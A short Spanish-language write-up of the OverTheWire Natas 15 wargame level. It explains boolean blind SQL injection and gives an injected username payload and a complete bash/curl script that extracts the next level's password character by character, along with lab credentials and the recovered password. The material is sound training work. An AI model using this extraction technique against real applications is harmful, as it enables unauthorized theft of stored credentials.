Aca tenemos un ejemplo de sqli blind. Tenemos una pagina que solo nos avisa si encuentra o no en la bd cierto usuario. Con esto podemos modificar la query agregando 
natas16" and password like binary "%X%"; -- -

vemos que nos dice que el user existe es porque encontro ademas que la password contiene al menos una X dentro.
Podriamos ir probando a mano todos los caracteres posibles hasta armar la password a prueba y error, o podemos armarnos un script.

En este caso elegi hacerlo en bash, pero luego me di cuenta que es muy muy lento


```
#!/bin/bash

  

# Define la URL, el usuario y la contraseña

url="http://natas15.natas.labs.overthewire.org/index.php"

user="natas15"

password="SdqIqBsFcz3yotlNYErZSZwblkm0lrvx"

  

# Definir el conjunto de caracteres (a-z, A-Z, 0-9)

charset="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

  

# Variable para almacenar la password que estamos construyendo

found_password=""

  

# Iterar a través de los caracteres y tratar de encontrar la password

while true; do

  found_char=""

  

  # Probar cada carácter en el charset

  for char in $(echo $charset | fold -w1); do

    # Construir el valor de 'username' con la consulta SQL

    current_username="natas16\" and password like binary \"$found_password$char%\"; -- -"

  

    echo "Probando password: $found_password$char"

  

    # Realizar el POST y guardar la respuesta

    response=$(curl -s -X POST -u "$user:$password" \

                       -H "Content-Type: application/x-www-form-urlencoded" \

                       --data-urlencode "username=$current_username" \

                       "$url")

  

    # Verificar si la respuesta contiene "This user exists."

    if echo "$response" | grep -q "This user exists."; then

      # Concatenar el carácter encontrado a la variable found_password

      found_password="$found_password$char"

      echo "Password válida hasta ahora: $found_password"

      found_char=$char

      break

    fi

  done

  

  # Si no se encontró un carácter válido, significa que hemos terminado

  if [ -z "$found_char" ]; then

    echo "No se encontraron más caracteres. Password completa: $found_password"

    break

  fi

done
```

Esto lo que hace es va iterando sobre los chars que prueba, esperando el tiempo suficiente por fuerza bruta obtenemos hPkjKYviLQctEW33QmuXL6eDVfMW4sGo

(podriamos pedirle a chat gpt que genere el mismo script en python que seguro va volando)